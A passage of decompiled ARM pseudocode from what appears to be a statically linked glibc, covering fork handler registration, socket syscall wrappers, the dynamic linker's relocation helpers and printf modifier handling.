    *(int **)(iVar11 + -0x47c) = piVar12;
    piVar12[1] = (int)piVar15;
    DataMemoryBarrier(0x1b);
    *piVar12 = (int)piVar15;
  }
  else {
    *piVar15 = (int)puVar17;
    *(undefined4 **)(iVar11 + -0x47c) = puVar17;
    puVar17[1] = piVar15;
    DataMemoryBarrier(0x1b);
    *puVar17 = piVar15;
  }
  iVar5 = 0;
  __run_postfork_handlers(1,bVar2,puVar4,uVar8);
LAB_0001da4e:
  if (**(int **)(DAT_0001dc0c + 0x1da56 + DAT_0001dbb0) != local_2c) {
    __stack_chk_fail();
  }
  return iVar5;
}

// ---- __register_atfork @ 0001dc50 ----

undefined4
__register_atfork(undefined4 param_1,undefined4 param_2,undefined4 param_3,undefined4 param_4)

{
  uint uVar1;
  int iVar2;
  int *piVar3;
  undefined4 *puVar4;
  void *__ptr;
  uint uVar5;
  int iVar6;
  void *pvVar7;
  bool bVar8;
  
  piVar3 = (int *)(DAT_0001dd94 + 0x1dc60);
  do {
    ExclusiveAccess(piVar3);
    bVar8 = *piVar3 == 0;
    if (!bVar8) goto LAB_0001dc76;
    bVar8 = (bool)hasExclusiveAccess(piVar3);
  } while (!bVar8);
  *piVar3 = 1;
  DataMemoryBarrier(0x1b);
LAB_0001dc76:
  if (!bVar8) {
    __lll_lock_wait_private(piVar3);
  }
  iVar2 = DAT_0001dd98;
  piVar3 = (int *)(DAT_0001dd98 + 0x1dc7e);
  if (*(int *)(DAT_0001dd98 + 0x1dc86) == 0 && *(int *)(DAT_0001dd98 + 0x1dc8a) == 0) {
    iVar6 = 0;
    *(undefined4 *)(DAT_0001dd98 + 0x1dc8e) = 0;
    *(undefined4 *)(iVar2 + 0x1dc92) = 0x30;
    *(int *)(iVar2 + 0x1dc96) = iVar2 + 0x1dc9e;
LAB_0001dc94:
    puVar4 = (undefined4 *)(iVar6 * 0x18 + *(int *)(DAT_0001dd9c + 0x1dcb2));
LAB_0001dca2:
    iVar2 = DAT_0001dda0;
    *(int *)(DAT_0001dda0 + 0x1dcb8) = iVar6 + 1;
    if (puVar4 != (undefined4 *)0x0) {
      uVar1 = *(uint *)(iVar2 + 0x1dcb0);
      uVar5 = *(uint *)(iVar2 + 0x1dcb4);
      *puVar4 = param_1;
      puVar4[1] = param_2;
      puVar4[2] = param_3;
      puVar4[3] = param_4;
      iVar2 = DAT_0001dda4;
      if (!CARRY4(uVar5,(uint)(0xfffffffe < uVar1))) {
        iVar6 = uVar5 + (0xfffffffe < uVar1);
        puVar4[4] = uVar1 + 1;
        puVar4[5] = iVar6;
        piVar3 = (int *)(iVar2 + 0x1dcd8);
        *(uint *)(iVar2 + 0x1dce0) = uVar1 + 1;
        *(int *)(iVar2 + 0x1dce4) = iVar6;
        DataMemoryBarrier(0x1b);
        do {
          ExclusiveAccess(piVar3);
          iVar2 = *piVar3;
          bVar8 = (bool)hasExclusiveAccess(piVar3);
        } while (!bVar8);
        *piVar3 = 0;
        if (1 < iVar2) {
          __lll_lock_wake_private();
        }
        return 0;
      }
      __libc_fatal(DAT_0001ddb4 + 0x1dd92,uVar1,uVar5 + (0xfffffffe < uVar1));
    }
  }
  else {
    if (*(int *)(DAT_0001dd98 + 0x1dc92) == -1) {
      DataMemoryBarrier(0x1b);
      do {
        ExclusiveAccess(piVar3);
        iVar2 = *piVar3;
        bVar8 = (bool)hasExclusiveAccess(piVar3);
      } while (!bVar8);
      *piVar3 = 0;
      goto joined_r0x0001dd34;
    }
    iVar6 = *(int *)(DAT_0001dd98 + 0x1dc8e);
    if (iVar6 != *(int *)(DAT_0001dd98 + 0x1dc92)) goto LAB_0001dc94;
    pvVar7 = (void *)(DAT_0001dd98 + 0x1dc9e);
    iVar6 = __libc_dynarray_emplace_enlarge(DAT_0001dd98 + 0x1dc8e,pvVar7,0x18);
    __ptr = *(void **)(iVar2 + 0x1dc96);
    if (iVar6 != 0) {
      iVar6 = *(int *)(iVar2 + 0x1dc8e);
      puVar4 = (undefined4 *)(iVar6 * 0x18 + (int)__ptr);
      goto LAB_0001dca2;
    }
    if (__ptr != pvVar7) {
      free(__ptr);
    }
    iVar2 = DAT_0001dda8;
    iVar6 = DAT_0001dda8 + 0x1dd80;
    *(undefined4 *)(DAT_0001dda8 + 0x1dd70) = 0;
    *(undefined4 *)(iVar2 + 0x1dd74) = 0xffffffff;
    *(int *)(iVar2 + 0x1dd78) = iVar6;
  }
  DataMemoryBarrier(0x1b);
  piVar3 = (int *)(DAT_0001ddac + 0x1dd74);
  do {
    ExclusiveAccess(piVar3);
    iVar2 = *piVar3;
    bVar8 = (bool)hasExclusiveAccess(piVar3);
  } while (!bVar8);
  *piVar3 = 0;
joined_r0x0001dd34:
  if (1 < iVar2) {
    __lll_lock_wake_private(DAT_0001ddb0 + 0x1dd88);
  }
  return 0xc;
}

// ---- __unregister_atfork @ 0001ddb8 ----

void __unregister_atfork(int param_1)

{
  undefined4 uVar1;
  int iVar2;
  undefined4 uVar3;
  int *piVar4;
  undefined4 *puVar5;
  undefined4 uVar6;
  uint uVar7;
  undefined4 *puVar8;
  undefined4 *puVar9;
  int iVar10;
  undefined4 *puVar11;
  undefined4 *puVar12;
  bool bVar13;
  
  piVar4 = (int *)(DAT_0001de8c + 0x1ddc6);
  do {
    ExclusiveAccess(piVar4);
    bVar13 = *piVar4 == 0;
    if (!bVar13) goto LAB_0001ddd8;
    bVar13 = (bool)hasExclusiveAccess(piVar4);
  } while (!bVar13);
  *piVar4 = 1;
  DataMemoryBarrier(0x1b);
LAB_0001ddd8:
  if (!bVar13) {
    __lll_lock_wait_private(piVar4);
  }
  iVar10 = *(int *)(DAT_0001de90 + 0x1ddf0);
  if (iVar10 != 0) {
    iVar2 = 0;
    puVar5 = *(undefined4 **)(DAT_0001de90 + 0x1ddf8);
    do {
      iVar2 = iVar2 + 1;
      if (param_1 == puVar5[3]) {
        puVar8 = puVar5 + 6;
        puVar12 = *(undefined4 **)(DAT_0001de90 + 0x1ddf8) + iVar10 * 6;
        while (puVar9 = puVar8, puVar11 = puVar5, puVar8 != puVar12) {
          while (puVar8 = puVar9 + 6, puVar5 = puVar11, puVar9[3] != param_1) {
            uVar1 = puVar9[1];
            uVar3 = puVar9[2];
            uVar6 = puVar9[3];
            *puVar11 = *puVar9;
            puVar11[1] = uVar1;
            puVar11[2] = uVar3;
            puVar11[3] = uVar6;
            puVar5 = puVar11 + 6;
            uVar1 = puVar9[5];
            puVar11[4] = puVar9[4];
            puVar11[5] = uVar1;
            puVar9 = puVar8;
            puVar11 = puVar5;
            if (puVar8 == puVar12) goto LAB_0001de2c;
          }
        }
LAB_0001de2c:
        if (puVar12 != puVar5) {
          bVar13 = false;
          uVar7 = 0;
          do {
            uVar7 = uVar7 + 1;
            if (iVar10 != 0) {
              iVar10 = iVar10 + -1;
              bVar13 = true;
            }
          } while (uVar7 < (uint)(((int)puVar12 - (int)puVar5 >> 3) * -0x55555555));
          if (bVar13) {
            *(int *)(DAT_0001de94 + 0x1de6c) = iVar10;
          }
        }
        break;
      }
      puVar5 = puVar5 + 6;
    } while (iVar10 != iVar2);
  }
  DataMemoryBarrier(0x1b);
  piVar4 = (int *)(DAT_0001de98 + 0x1de68);
  do {
    ExclusiveAccess(piVar4);
    iVar10 = *piVar4;
    bVar13 = (bool)hasExclusiveAccess(piVar4);
  } while (!bVar13);
  *piVar4 = 0;
  if (1 < iVar10) {
    __lll_lock_wake_private();
    return;
  }
  return;
}

// ---- __run_prefork_handlers @ 0001de9c ----

undefined8 __run_prefork_handlers(int param_1)

{
  uint *puVar1;
  uint *puVar2;
  undefined8 uVar3;
  int iVar4;
  int *piVar5;
  uint uVar6;
  int iVar7;
  code *pcVar8;
  uint uVar9;
  uint unaff_r5;
  uint uVar10;
  uint unaff_r8;
  int *unaff_r9;
  bool bVar11;
  
  if (param_1 != 0) {
    piVar5 = (int *)(DAT_0001dfa8 + 0x1deae);
    do {
      ExclusiveAccess(piVar5);
      bVar11 = *piVar5 == 0;
      if (!bVar11) goto LAB_0001dec0;
      bVar11 = (bool)hasExclusiveAccess(piVar5);
    } while (!bVar11);
    *piVar5 = 1;
    DataMemoryBarrier(0x1b);
LAB_0001dec0:
    if (!bVar11) {
      __lll_lock_wait_private();
    }
  }
  iVar4 = DAT_0001dfb0;
  uVar6 = *(uint *)(DAT_0001dfac + 0x1ded8);
  uVar3 = *(undefined8 *)(DAT_0001dfac + 0x1ded0);
  if (uVar6 == 0) {
    return uVar3;
  }
  uVar9 = uVar6 - 1;
  piVar5 = (int *)(DAT_0001dfb0 + 0x1dee2);
  uVar10 = uVar6;
  if (uVar6 <= uVar9) goto LAB_0001df3e;
LAB_0001dee4:
  iVar7 = *(int *)(iVar4 + 0x1defa);
  unaff_r9 = (int *)(iVar7 + uVar9 * 0x18);
  pcVar8 = *(code **)(iVar7 + uVar9 * 0x18);
  unaff_r5 = unaff_r9[4];
  unaff_r8 = unaff_r9[5];
  if (pcVar8 != (code *)0x0) {
    if (param_1 != 0) goto LAB_0001df44;
    (*pcVar8)();
    uVar6 = *(uint *)(iVar4 + 0x1def2);
    iVar7 = *(int *)(iVar4 + 0x1defa);
  }
  do {
    iVar7 = uVar10 * 0x18 + iVar7;
    do {
      uVar10 = uVar9;
      if (uVar10 == 0) {
        return uVar3;
      }
      if (uVar6 <= uVar10 - 1) {
        uVar6 = __libc_dynarray_at_failure();
        break;
      }
      puVar1 = (uint *)(iVar7 + -0x20);
      puVar2 = (uint *)(iVar7 + -0x1c);
      iVar7 = iVar7 + -0x18;
      uVar9 = uVar10 - 1;
    } while (unaff_r8 < *puVar2 || *puVar2 - unaff_r8 < (uint)(unaff_r5 <= *puVar1));
    uVar9 = uVar10 - 1;
    if (uVar9 < uVar6) goto LAB_0001dee4;
LAB_0001df3e:
    __libc_dynarray_at_failure(uVar6,uVar9);
LAB_0001df44:
    DataMemoryBarrier(0x1b);
    do {
      ExclusiveAccess(piVar5);
      iVar7 = *piVar5;
      bVar11 = (bool)hasExclusiveAccess(piVar5);
    } while (!bVar11);
    *piVar5 = 0;
    if (iVar7 < 2) {
      (*(code *)*unaff_r9)();
    }
    else {
      __lll_lock_wake_private(piVar5);
      (*(code *)*unaff_r9)();
    }
    iVar7 = DAT_0001dfb4;
    unaff_r9 = (int *)(DAT_0001dfb4 + 0x1df6c);
    do {
      ExclusiveAccess(unaff_r9);
      bVar11 = *unaff_r9 == 0;
      if (!bVar11) goto LAB_0001df7e;
      bVar11 = (bool)hasExclusiveAccess(unaff_r9);
    } while (!bVar11);
    *unaff_r9 = 1;
    DataMemoryBarrier(0x1b);
LAB_0001df7e:
    if (!bVar11) {
      __lll_lock_wait_private(unaff_r9);
    }
    uVar6 = *(uint *)(iVar7 + 0x1df7c);
    iVar7 = *(int *)(iVar7 + 0x1df84);
  } while( true );
}

// ---- __run_postfork_handlers @ 0001dfb8 ----

void __run_postfork_handlers(int param_1,int param_2,uint param_3,uint param_4)

{
  int iVar1;
  int iVar2;
  uint uVar3;
  int iVar4;
  int *piVar5;
  int iVar6;
  int extraout_r1;
  int extraout_r2;
  int iVar7;
  int extraout_r3;
  code *pcVar8;
  int iVar9;
  uint uVar10;
  uint uVar11;
  uint uVar12;
  int *piVar13;
  bool bVar14;
  
  iVar2 = DAT_0001e15c;
  iVar1 = DAT_0001e158;
  iVar9 = DAT_0001e154;
  piVar13 = (int *)(DAT_0001e154 + 0x1dfca);
  uVar3 = *(uint *)(DAT_0001e154 + 0x1dfda);
  if (uVar3 != 0) {
    uVar10 = 0;
LAB_0001dff2:
    iVar6 = uVar10 * 0x18;
    iVar7 = *(int *)(iVar9 + 0x1dfe2) + iVar6;
    uVar11 = *(uint *)(iVar7 + 0x10);
    uVar12 = *(uint *)(iVar7 + 0x14);
    if (uVar12 < param_4 || param_4 - uVar12 < (uint)(uVar11 <= param_3)) {
      if (param_2 != 0) goto LAB_0001e02e;
      if (param_1 == 1) {
        if (*(code **)(iVar7 + 8) != (code *)0x0) {
          (**(code **)(iVar7 + 8))();
          goto LAB_0001e0b6;
        }
      }
      else if ((param_1 == 2) && (*(code **)(iVar7 + 4) != (code *)0x0)) {
        (**(code **)(iVar7 + 4))();
LAB_0001e0b6:
        uVar3 = *(uint *)(iVar1 + 0x1dff4);
        if (uVar3 <= uVar10) goto LAB_0001e07c;
        goto LAB_0001e0be;
      }
LAB_0001e01a:
      uVar10 = uVar10 + 1;
      do {
        if (uVar3 <= uVar10) break;
        uVar3 = *(uint *)(iVar2 + 0x1dffe);
        if (uVar10 < uVar3) goto LAB_0001dff2;
        __libc_dynarray_at_failure(uVar3,uVar10);
        iVar6 = extraout_r1;
        param_2 = extraout_r2;
        iVar7 = extraout_r3;
LAB_0001e02e:
        DataMemoryBarrier(0x1b);
        do {
          ExclusiveAccess(piVar13);
          iVar4 = *piVar13;
          bVar14 = (bool)hasExclusiveAccess(piVar13);
        } while (!bVar14);
        *piVar13 = 0;
        if (iVar4 < 2) {
          if (param_1 == 1) goto LAB_0001e108;
LAB_0001e050:
          if (param_1 == 2) {
            pcVar8 = *(code **)(iVar7 + 4);
            goto joined_r0x0001e10c;
          }
        }
        else {
          __lll_lock_wake_private(piVar13);
          if (param_1 != 1) goto LAB_0001e050;
LAB_0001e108:
          pcVar8 = *(code **)(iVar7 + 8);
joined_r0x0001e10c:
          if (pcVar8 != (code *)0x0) {
            (*pcVar8)();
          }
        }
        piVar5 = (int *)(DAT_0001e160 + 0x1e05e);
        do {
          ExclusiveAccess(piVar5);
          bVar14 = *piVar5 == 0;
          if (!bVar14) goto LAB_0001e072;
          bVar14 = (bool)hasExclusiveAccess(piVar5);
        } while (!bVar14);
        *piVar5 = 1;
        DataMemoryBarrier(0x1b);
LAB_0001e072:
        if (!bVar14) {
          __lll_lock_wait_private();
        }
        uVar3 = *(uint *)(iVar1 + 0x1dff4);
        if (uVar10 < uVar3) {
LAB_0001e0be:
          iVar7 = *(int *)(iVar1 + 0x1dffc);
          if (uVar12 == *(uint *)(iVar7 + iVar6 + 0x14) && uVar11 == *(uint *)(iVar7 + iVar6 + 0x10)
             ) goto LAB_0001e01a;
        }
        else {
LAB_0001e07c:
          if (uVar3 == 0) break;
          iVar7 = *(int *)(iVar1 + 0x1dffc);
        }
        uVar10 = 0;
        while (*(uint *)(iVar7 + 0x14) < uVar12 ||
               uVar12 - *(uint *)(iVar7 + 0x14) < (uint)(*(uint *)(iVar7 + 0x10) <= uVar11)) {
          uVar10 = uVar10 + 1;
          iVar7 = iVar7 + 0x18;
          if (uVar3 <= uVar10) goto LAB_0001e0d6;
        }
      } while( true );
    }
  }
LAB_0001e0d6:
  if (param_2 != 0) {
    DataMemoryBarrier(0x1b);
    piVar13 = (int *)(DAT_0001e164 + 0x1e13c);
    do {
      ExclusiveAccess(piVar13);
      iVar9 = *piVar13;
      bVar14 = (bool)hasExclusiveAccess(piVar13);
    } while (!bVar14);
    *piVar13 = 0;
    if (1 < iVar9) {
      __lll_lock_wake_private();
      return;
    }
  }
  return;
}

// ---- __libc_atfork_freemem @ 0001e168 ----

void __libc_atfork_freemem(void)

{
  undefined8 uVar1;
  int *piVar2;
  int iVar3;
  bool bVar4;
  
  piVar2 = (int *)(DAT_0001e1d8 + 0x1e172);
  do {
    ExclusiveAccess(piVar2);
    bVar4 = *piVar2 == 0;
    if (!bVar4) goto LAB_0001e184;
    bVar4 = (bool)hasExclusiveAccess(piVar2);
  } while (!bVar4);
  *piVar2 = 1;
  DataMemoryBarrier(0x1b);
LAB_0001e184:
  if (!bVar4) {
    __lll_lock_wait_private();
  }
  if (*(void **)(DAT_0001e1dc + 0x1e1a4) != (void *)(DAT_0001e1dc + 0x1e1ac)) {
    free(*(void **)(DAT_0001e1dc + 0x1e1a4));
  }
  iVar3 = DAT_0001e1e0;
  uVar1 = DAT_0001e1d0;
  piVar2 = (int *)(DAT_0001e1e0 + 0x1e1a4);
  *(int *)(DAT_0001e1e0 + 0x1e1bc) = DAT_0001e1e0 + 0x1e1c4;
  *(undefined8 *)(iVar3 + 0x1e1b4) = uVar1;
  DataMemoryBarrier(0x1b);
  do {
    ExclusiveAccess(piVar2);
    iVar3 = *piVar2;
    bVar4 = (bool)hasExclusiveAccess(piVar2);
  } while (!bVar4);
  *piVar2 = 0;
  if (1 < iVar3) {
    __lll_lock_wake_private();
    return;
  }
  return;
}

// ---- connect @ 00020038 ----

int connect(int __fd,sockaddr *__addr,socklen_t __len)

{
  int iVar1;
  
  iVar1 = __syscall_cancel(__fd);
  return iVar1;
}

// ---- recvfrom @ 000201d0 ----

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  ssize_t sVar1;
  
  sVar1 = __syscall_cancel(__fd);
  return sVar1;
}

// ---- sendto @ 00020204 ----

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  ssize_t sVar1;
  
  sVar1 = __syscall_cancel(__fd);
  return sVar1;
}

// ---- socket @ 00020340 ----

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  
  software_interrupt(0);
  if ((uint)__domain < 0xfffff000) {
    return __domain;
  }
  iVar1 = __syscall_error();
  return iVar1;
}

// ---- __getrandom_fork_subprocess @ 00022400 ----

void __getrandom_fork_subprocess(void)

{
  return;
}

// ---- __isoc23_strtoul @ 00022914 ----

void __isoc23_strtoul(void)

{
  undefined4 in_cr0;
  undefined4 in_cr13;
  
  coprocessor_movefromRt(0xf,0,3,in_cr13,in_cr0);
  ____strtoul_l_internal();
  return;
}

// ---- __isoc23_strtoul_l @ 00022cbc ----

void __isoc23_strtoul_l(void)

{
  ____strtoul_l_internal();
  return;
}

// ---- _Fork @ 0002ce98 ----

uint _Fork(undefined4 param_1,undefined4 param_2)

{
  uint uVar1;
  int iVar2;
  int iVar3;
  undefined4 in_cr0;
  undefined4 in_cr13;
  undefined1 auStack_24 [8];
  int local_1c;
  
  iVar2 = coprocessor_movefromRt(0xf,0,3,in_cr13,in_cr0);
  iVar3 = DAT_0002cf44 + 0x2ceb4;
  local_1c = **(int **)(DAT_0002cf3c + 0x2cea4 + DAT_0002cf40);
  __abort_lock_rdlock(auStack_24,param_2,DAT_0002cf3c + 0x2cea4,0);
  uVar1 = __libc_do_syscall(0x1200011,0,0,0);
  if (uVar1 < 0xfffff001) {
    if (uVar1 == 0) {
      *(int *)(iVar2 + -0x474) = iVar2 + -0x474;
      __libc_do_syscall(iVar2 + -0x474,0xc);
      if (*(int *)(iVar3 + DAT_0002cf48) != 0) {
        __getrandom_fork_subprocess();
      }
    }
  }
  else {
    iVar3 = -uVar1;
    uVar1 = 0xffffffff;
    *(int *)(iVar2 + *(int *)(DAT_0002cf38 + 0x2cf2e)) = iVar3;
  }
  __abort_lock_unlock(auStack_24);
  if (**(int **)(DAT_0002cf4c + 0x2cf0e + DAT_0002cf40) == local_1c) {
    return uVar1;
  }
  __stack_chk_fail();
}

// ---- expand_dynamic_string_token @ 0002f860 ----

void expand_dynamic_string_token(int param_1,char *param_2)

{
  int iVar1;
  size_t sVar2;
  char *__s;
  uint uVar3;
  void *pvVar4;
  uint uVar5;
  int iVar6;
  
  iVar6 = DAT_0002f8f4 + 0x2f870;
  iVar1 = _dl_dst_count(param_2);
  if (iVar1 == 0) {
    strdup(param_2);
    return;
  }
  sVar2 = strlen(param_2);
  __s = *(char **)(param_1 + 0x1c0);
  if (__s == (char *)0x0) {
    if (**(char **)(param_1 + 4) != '\0') {
      __libc_assert_fail(DAT_0002f904 + 0x2f8f2,DAT_0002f900 + 0x2f8f0,0x188,DAT_0002f8fc + 0x2f8ee)
      ;
    }
    __s = (char *)_dl_get_origin();
    *(char **)(param_1 + 0x1c0) = __s;
    if ((char *)0xfffffffd < __s + -1) goto LAB_0002f8d8;
  }
  else if (__s == (char *)0xffffffff) {
LAB_0002f8d8:
    uVar3 = 0;
    goto LAB_0002f896;
  }
  uVar3 = strlen(__s);
LAB_0002f896:
  uVar5 = **(uint **)(iVar6 + DAT_0002f8f8);
  if (uVar5 < 0x17) {
    uVar5 = 0x17;
  }
  if (uVar5 < uVar3) {
    uVar5 = uVar3;
  }
  pvVar4 = malloc(iVar1 * (uVar5 - 4) + sVar2 + 1);
  if (pvVar4 != (void *)0x0) {
    _dl_dst_substitute(param_1,param_2,pvVar4);
    return;
  }
  return;
}

// ---- relocate_pc24 @ 00032e48 ----

void relocate_pc24(int param_1,int param_2,uint *param_3,int param_4)

{
  int iVar1;
  void *pvVar2;
  uint uVar3;
  int iVar4;
  uint *puVar5;
  int *piVar6;
  uint uVar7;
  
  iVar4 = DAT_00032f38;
  uVar7 = (param_2 + param_4) - (int)param_3;
  if ((uVar7 & 0xfe000000) != 0xfe000000 && (uVar7 & 0xfe000000) != 0) {
    piVar6 = (int *)(DAT_00032f38 + 0x32e78);
    pvVar2 = (void *)*piVar6;
    if (pvVar2 == (void *)0x0) {
      puVar5 = *(uint **)(DAT_00032f34 + 0x32e62 + DAT_00032f3c);
      pvVar2 = mmap((void *)0x0,*puVar5,7,0x22,-1,0);
      if (pvVar2 == (void *)0xffffffff) {
        _dl_signal_error(0,*(undefined4 *)(param_1 + 4),0,DAT_00032f54 + 0x32f32);
      }
      iVar4 = *(int *)(iVar4 + 0x32e7c);
      *piVar6 = (int)pvVar2;
      if (iVar4 != 0) {
        __libc_assert_fail(DAT_00032f4c + 0x32f12,DAT_00032f48 + 0x32f10,0x107,
                           DAT_00032f44 + 0x32f0e);
      }
    }
    else {
      iVar4 = *(int *)(DAT_00032f38 + 0x32e7c);
      puVar5 = *(uint **)(DAT_00032f34 + 0x32e62 + DAT_00032f3c);
    }
    iVar1 = DAT_00032f40;
    *(undefined4 *)((int)pvVar2 + iVar4) = 0xe51ff004;
    uVar3 = *puVar5;
    *(int *)((int)pvVar2 + iVar4 + 4) = param_2;
    uVar7 = (int)pvVar2 + (param_4 - (int)param_3) + iVar4;
    *(uint *)(iVar1 + 0x32e9e) = iVar4 + 8U;
    if (uVar3 <= iVar4 + 8U) {
      *(undefined4 *)(iVar1 + 0x32e9a) = 0;
      *(undefined4 *)(iVar1 + 0x32e9e) = 0;
    }
    if ((uVar7 & 0xfe000000) != 0xfe000000 && (uVar7 & 0xfe000000) != 0) {
      _dl_signal_error(0,*(undefined4 *)(param_1 + 4),0,DAT_00032f50 + 0x32f22);
    }
  }
  *param_3 = *param_3 & 0xff000000 | (uVar7 << 6) >> 8;
  return;
}

// ---- register_printf_modifier @ 00041818 ----

undefined4 register_printf_modifier(uint *param_1)

{
  int *piVar1;
  undefined4 *puVar2;
  void *pvVar3;
  undefined4 uVar4;
  int iVar5;
  uint uVar6;
  uint *puVar7;
  uint *puVar8;
  bool bVar9;
  undefined4 in_cr0;
  undefined4 in_cr13;
  
  uVar6 = *param_1;
  puVar7 = param_1;
  if (uVar6 == 0) {
LAB_0004182e:
    uVar4 = 0x16;
LAB_00041830:
    iVar5 = coprocessor_movefromRt(0xf,0,3,in_cr13,in_cr0);
    *(undefined4 *)(iVar5 + *(int *)(DAT_000418f4 + 0x4183e)) = uVar4;
    return 0xffffffff;
  }
  do {
    if (0xff < uVar6) goto LAB_0004182e;
    puVar7 = puVar7 + 1;
    uVar6 = *puVar7;
  } while (uVar6 != 0);
  if (*(int *)(DAT_000418f8 + 0x4184a) - 0x10U < 8) {
    uVar4 = 0x1c;
    goto LAB_00041830;
  }
  piVar1 = (int *)(DAT_000418f8 + 0x4184e);
  do {
    ExclusiveAccess(piVar1);
    bVar9 = *piVar1 == 0;
    if (!bVar9) goto LAB_00041868;
    bVar9 = (bool)hasExclusiveAccess(piVar1);
  } while (!bVar9);
  *piVar1 = 1;
  DataMemoryBarrier(0x1b);
LAB_00041868:
  if (!bVar9) {
    __lll_lock_wait_private();
  }
  iVar5 = DAT_000418fc;
  if (*(int *)(DAT_000418fc + 0x41878) == 0) {
    pvVar3 = calloc(0xff,4);
    *(void **)(iVar5 + 0x41878) = pvVar3;
    if (pvVar3 != (void *)0x0) goto LAB_00041872;
  }
  else {
LAB_00041872:
    puVar2 = (undefined4 *)malloc(((int)puVar7 - (int)param_1) + 8);
    iVar5 = DAT_00041900;
    if (puVar2 != (undefined4 *)0x0) {
      puVar8 = (uint *)(DAT_00041900 + 0x4188c);
      *puVar2 = *(undefined4 *)(*(int *)(DAT_00041900 + 0x41894) + (*param_1 & 0xff) * 4);
      uVar6 = *puVar8;
      puVar2[1] = 1 << (uVar6 & 0xff);
      *puVar8 = uVar6 + 1;
      wmemcpy(puVar2 + 2,(wchar_t *)(param_1 + 1),(int)puVar7 - (int)param_1 >> 2);
      uVar4 = puVar2[1];
      *(undefined4 **)(*(int *)(iVar5 + 0x41894) + (uint)(byte)*param_1 * 4) = puVar2;
      goto LAB_000418b4;
    }
  }
  uVar4 = 0xffffffff;
LAB_000418b4:
  DataMemoryBarrier(0x1b);
  piVar1 = (int *)(DAT_00041904 + 0x418c4);
  do {
    ExclusiveAccess(piVar1);
    iVar5 = *piVar1;
    bVar9 = (bool)hasExclusiveAccess(piVar1);
  } while (!bVar9);
  *piVar1 = 0;
  if (iVar5 < 2) {
    return uVar4;
  }
  __lll_lock_wake_private();
  return uVar4;
}

// ---- __handle_registered_modifier_mb @ 00041908 ----

undefined4 __handle_registered_modifier_mb(undefined4 *param_1,int param_2)

{
  byte *pbVar1;
  uint *puVar2;
  int *piVar3;
  uint uVar4;
  uint *puVar5;
  int iVar6;
  uint uVar7;
  byte *pbVar8;
  int iVar9;
  byte *pbVar10;
  int iVar11;
  byte *pbVar12;
  
  pbVar8 = (byte *)*param_1;
  piVar3 = *(int **)(*(int *)(DAT_000419c4 + 0x4191e) + (uint)*pbVar8 * 4);
  if (piVar3 != (int *)0x0) {
    pbVar10 = (byte *)0x0;
    iVar9 = 0;
    iVar11 = 0;
    pbVar1 = pbVar8 + 1;
    uVar7 = (uint)*pbVar1;
    if (uVar7 == 0) goto LAB_00041996;
    do {
      while( true ) {
        uVar4 = uVar7;
        puVar2 = (uint *)(piVar3 + 2);
        pbVar12 = pbVar1;
        do {
          puVar5 = puVar2;
          if (*puVar5 == 0) {
            if ((int)pbVar12 - (int)pbVar8 <= iVar9) goto LAB_00041962;
            iVar11 = piVar3[1];
            iVar9 = (int)pbVar12 - (int)pbVar8;
            piVar3 = (int *)*piVar3;
            pbVar10 = pbVar12;
            goto joined_r0x0004195c;
          }
          if (uVar4 != *puVar5) goto LAB_00041962;
          pbVar12 = pbVar12 + 1;
          uVar4 = (uint)*pbVar12;
          puVar2 = puVar5 + 1;
        } while (uVar4 != 0);
        if (puVar5[1] != 0) break;
        while( true ) {
          if (iVar9 < (int)pbVar12 - (int)pbVar8) {
            iVar11 = piVar3[1];
            pbVar10 = pbVar12;
            iVar9 = (int)pbVar12 - (int)pbVar8;
          }
          piVar3 = (int *)*piVar3;
          if (piVar3 == (int *)0x0) goto LAB_00041968;
          if (uVar7 != 0) break;
LAB_00041996:
          iVar6 = piVar3[2];
          while (pbVar12 = pbVar1, iVar6 != 0) {
            piVar3 = (int *)*piVar3;
            if (piVar3 == (int *)0x0) goto LAB_00041968;
            iVar6 = piVar3[2];
          }
        }
      }
LAB_00041962:
      piVar3 = (int *)*piVar3;
joined_r0x0004195c:
    } while (piVar3 != (int *)0x0);
LAB_00041968:
    if (iVar11 != 0) {
      *(ushort *)(param_2 + 0xe) = (ushort)iVar11 | *(ushort *)(param_2 + 0xe);
      *param_1 = pbVar10;
      return 0;
    }
  }
  return 1;
}

// ---- __handle_registered_modifier_wc @ 000419c8 ----

undefined4 __handle_registered_modifier_wc(undefined4 *param_1,int param_2)

{
  int *piVar1;
  int *piVar2;
  int *piVar3;
  int iVar4;
  int *piVar5;
  uint uVar6;
  int iVar7;
  int iVar8;
  int *piVar9;
  int *piVar10;
  int iVar11;
  int *piVar12;
  
  piVar9 = (int *)*param_1;
  piVar3 = *(int **)(*(int *)(DAT_00041a78 + 0x419de) + *piVar9 * 4);
  if (piVar3 != (int *)0x0) {
    piVar10 = (int *)0x0;
    iVar8 = 0;
    iVar11 = 0;
    piVar1 = piVar9 + 1;
    do {
      if (*piVar1 != 0) {
        do {
          piVar2 = piVar3 + 2;
          iVar7 = *piVar1;
          piVar12 = piVar1;
          do {
            piVar5 = piVar2;
            iVar4 = *piVar5;
            uVar6 = iVar4 - iVar7;
            if (uVar6 != 0) {
              uVar6 = 1;
            }
            if (iVar4 == 0) {
              uVar6 = uVar6 | 1;
            }
            if (uVar6 != 0) goto joined_r0x00041a18;
            piVar12 = piVar12 + 1;
            iVar7 = *piVar12;
            piVar2 = piVar5 + 1;
          } while (iVar7 != 0);
          iVar4 = piVar5[1];
joined_r0x00041a18:
          if (iVar4 == 0) goto LAB_00041a1a;
          piVar3 = (int *)*piVar3;
          if (piVar3 == (int *)0x0) goto joined_r0x00041a36;
        } while( true );
      }
      while (piVar12 = piVar1, piVar3[2] != 0) {
        piVar3 = (int *)*piVar3;
        if (piVar3 == (int *)0x0) goto joined_r0x00041a36;
      }
LAB_00041a1a:
      iVar7 = (int)piVar12 - (int)piVar9 >> 2;
      if (iVar8 < iVar7) {
        iVar11 = piVar3[1];
        piVar10 = piVar12;
        iVar8 = iVar7;
      }
      piVar3 = (int *)*piVar3;
    } while (piVar3 != (int *)0x0);
joined_r0x00041a36:
    if (iVar11 != 0) {
      *(ushort *)(param_2 + 0xe) = (ushort)iVar11 | *(ushort *)(param_2 + 0xe);
      *param_1 = piVar10;
      return 0;
    }
  }
  return 1;
}

// ---- _IO_switch_to_main_wget_area @ 000423a0 ----

void _IO_switch_to_main_wget_area(uint *param_1)

{
  undefined4 uVar1;
  undefined4 uVar2;
  undefined4 *puVar3;
  undefined4 uVar4;
  
